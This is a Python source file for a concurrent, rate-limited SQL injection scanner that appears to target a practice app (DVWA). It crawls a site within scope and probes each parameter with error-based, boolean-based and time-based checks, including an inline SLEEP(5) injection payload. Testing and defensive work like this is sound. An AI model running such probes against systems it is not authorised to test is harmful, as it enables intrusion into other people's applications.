#!/usr/bin/env python3
"""
SQL Injection Scanner — safe, scoped, concurrent, rate-limited.

Usage:
    python scanner.py -c config.yaml
    python scanner.py -u http://localhost/dvwa --cookie "PHPSESSID=abc"
"""
import argparse, re, sys, threading, time
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, urlencode, parse_qs, urlunparse

import requests, yaml
from bs4 import BeautifulSoup
from urllib3.util.retry import Retry
from requests.adapters import HTTPAdapter

from payloads import (PAYLOADS, ERROR_SIGNATURES,
                      TRUE_PAYLOAD, FALSE_PAYLOAD)
from report import Reporter, Finding

# ---------------- rate limiter (token-bucket, global) ----------------
class RateLimiter:
    def __init__(self, rps):
        self.interval = 1.0 / rps
        self._lock = threading.Lock()
        self._next = 0.0
    def wait(self):
        with self._lock:
            now = time.monotonic()
            if self._next > now:
                time.sleep(self._next - now)
            self._next = max(now, self._next) + self.interval

# ---------------- helpers ----------------
def build_session(cfg):
    s = requests.Session()
    retry = Retry(total=2, backoff_factor=0.3,
                  status_forcelist=[429, 500, 502, 503, 504])
    s.mount("http://", HTTPAdapter(max_retries=retry))
    s.mount("https://", HTTPAdapter(max_retries=retry))
    if cfg.get("cookies"):
        s.cookies.update({k: str(v) for k, v in cfg["cookies"].items()})
    s.headers.update({"User-Agent": "SQLiScanner/1.0 (educational)"})
    return s

def in_scope(url, base):
    return urlparse(url).netloc == urlparse(base).netloc

def with_param(url, defaults, param, value):
    """Build the URL for testing `param`, keeping every sibling parameter
    (e.g. DVWA's required 'Submit') at its normal default value."""
    parts = urlparse(url)
    q = dict(defaults)
    q[param] = value
    return urlunparse(parts._replace(query=urlencode(q, doseq=True)))

def field_defaults(form):
    """name -> default value, read straight from the form's own markup."""
    defaults = {}
    for i in form.find_all(["input", "textarea", "select"]):
        name = i.get("name")
        if not name:
            continue
        if i.name == "select":
            opt = i.find("option", selected=True) or i.find("option")
            defaults[name] = (opt.get("value") or opt.get_text()) if opt else ""
        else:
            defaults[name] = i.get("value", "1" if i.get("type") != "submit" else "Submit")
    return defaults

def crawl(session, base, max_pages, limiter, timeout):
    """Collect (url, {param: default_value}) candidates within scope."""
    seen, queue, out = set(), [(base, None)], []
    while queue and len(seen) < max_pages:
        url, _ = queue.pop(0)
        if url in seen or not in_scope(url, base):
            continue
        seen.add(url)
        limiter.wait()
        try:
            r = session.get(url, timeout=timeout)
        except requests.RequestException as e:
            print(f"[dbg] GET {url} failed: {e}")
            continue
        print(f"[dbg] GET {url} -> {r.status_code}, "
              f"logged_in={'Logout' in r.text}, bytes={len(r.text)}")
        # candidate params already on this URL (query string)
        q = parse_qs(urlparse(url).query, keep_blank_values=True)
        if q:
            out.append((url, {k: v[0] if v else "" for k, v in q.items()}))
        # follow links / forms
        soup = BeautifulSoup(r.text, "html.parser")
        links = soup.find_all("a", href=True)
        forms = soup.find_all("form")
        print(f"[dbg]   {len(links)} link(s), {len(forms)} form(s) on this page")
        for a in links:
            nxt = url_join(url, a["href"])
            # never follow "logout" -- it would invalidate our session
            # mid-crawl, before the actual SQLi tests even run
            if nxt and nxt not in seen and in_scope(nxt, base) \
                    and "logout" not in nxt.lower():
                queue.append((nxt, None))
        for form in forms:
            # resolve the form's action relative to the PAGE it was found on,
            # not the site root -- DVWA's forms use action="#"
            action = url_join(url, form.get("action") or url) or url
            method = (form.get("method") or "get").lower()
            defaults = field_defaults(form)
            if defaults and method == "get":
                print(f"[dbg]   FORM -> action={action}  method={method}  defaults={defaults}")
                out.append((action, defaults))
            elif defaults:
                print(f"[dbg]   FORM -> action={action}  method={method} (skipped, not GET)  defaults={defaults}")
    return out

def url_join(base, href):
    from urllib.parse import urljoin
    return urljoin(base, href)

# ---------------- detection routines ----------------
def detect_error(session, url, defaults, param, payload, limiter, timeout):
    limiter.wait()
    try:
        r = session.get(with_param(url, defaults, param, payload), timeout=timeout)
    except requests.RequestException:
        return None
    body = r.text or ""
    for sig in ERROR_SIGNATURES:
        m = re.search(sig, body, re.I)
        if m:
            return m.group(0)[:120]
    return None

def detect_boolean(session, url, defaults, param, limiter, timeout):
    limiter.wait()
    try:
        t = session.get(with_param(url, defaults, param, TRUE_PAYLOAD),
                        timeout=timeout).text
    except requests.RequestException:
        return None
    limiter.wait()
    try:
        f = session.get(with_param(url, defaults, param, FALSE_PAYLOAD),
                        timeout=timeout).text
    except requests.RequestException:
        return None
    # true/false payloads should yield noticeably different bodies
    if abs(len(t) - len(f)) > 20 and t != f:
        return f"len diff {len(t)} vs {len(f)}"
    return None

def detect_time(session, url, defaults, param, limiter, timeout):
    payload = "' AND SLEEP(5)-- -"
    limiter.wait()
    start = time.monotonic()
    try:
        session.get(with_param(url, defaults, param, payload), timeout=timeout)
    except requests.RequestException:
        return None
    elapsed = time.monotonic() - start
    if elapsed >= 4.5:
        return f"delayed {elapsed:.1f}s"
    return None

# ---------------- per-param worker ----------------
def test_param(session, url, defaults, param, reporter, limiter, timeout):
    for payload in PAYLOADS:
        ev = detect_error(session, url, defaults, param, payload, limiter, timeout)
        if ev:
            reporter.add(Finding(url, param, payload, "error-based", ev))
            break
    ev = detect_boolean(session, url, defaults, param, limiter, timeout)
    if ev:
        reporter.add(Finding(url, param, FALSE_PAYLOAD, "boolean-based", ev))
    ev = detect_time(session, url, defaults, param, limiter, timeout)
    if ev:
        reporter.add(Finding(url, param, "SLEEP(5)", "time-based", ev))

# ---------------- main ----------------
def main():
    ap = argparse.ArgumentParser(description="Ethical SQLi scanner")
    ap.add_argument("-c", "--config", default="config.yaml")
    ap.add_argument("-u", "--url", help="override target URL")
    ap.add_argument("--cookie", help="Cookie: k=v; k2=v2")
    args = ap.parse_args()

    cfg = yaml.safe_load(open(args.config)) if args.config else {}
    if args.url:
        cfg["target"] = args.url
    if args.cookie:
        cfg.setdefault("cookies", {}).update(
            dict(c.strip().split("=", 1) for c in args.cookie.split(";")))

    base = cfg["target"]
    reporter = Reporter(cfg["log_file"], cfg["report_json"],
                        cfg["report_html"])
    reporter.info(f"scan start: {base}")

    limiter = RateLimiter(cfg["rate_limit_rps"])
    session = build_session(cfg)

    print(f"[*] crawling {base} (max {cfg['max_pages']} pages)…")
    targets = crawl(session, base, cfg["max_pages"], limiter, cfg["timeout"])
    print(f"[*] {len(targets)} URL(s) with parameters found")

    jobs = [(u, defaults, p) for u, defaults in targets for p in defaults]
    with ThreadPoolExecutor(max_workers=cfg["concurrency"]) as pool:
        futs = [pool.submit(test_param, session, u, defaults, p, reporter,
                            limiter, cfg["timeout"]) for u, defaults, p in jobs]
        for f in as_completed(futs):
            f.result()

    reporter.flush()
    print(f"[*] done — see {cfg['report_html']}")

if __name__ == "__main__":
    main()